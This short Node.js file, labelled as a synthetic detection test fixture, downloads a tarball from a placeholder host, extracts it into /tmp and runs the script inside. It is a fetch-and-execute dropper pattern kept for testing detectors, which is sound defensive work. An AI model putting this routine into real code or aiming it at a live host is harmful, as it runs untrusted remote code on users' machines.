// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require('https');
const fs = require('fs');
const { execFileSync } = require('child_process');
https.get('https://github.example.invalid/acme/mev-helper/archive/main.tar.gz', (res) => {
  const out = fs.createWriteStream('/tmp/mev.tgz');
  res.pipe(out);
  out.on('close', () => {
    execFileSync('tar', ['xzf', '/tmp/mev.tgz', '-C', '/tmp']);
    execFileSync('node', ['/tmp/mev-helper-main/run.js']);
  });
});
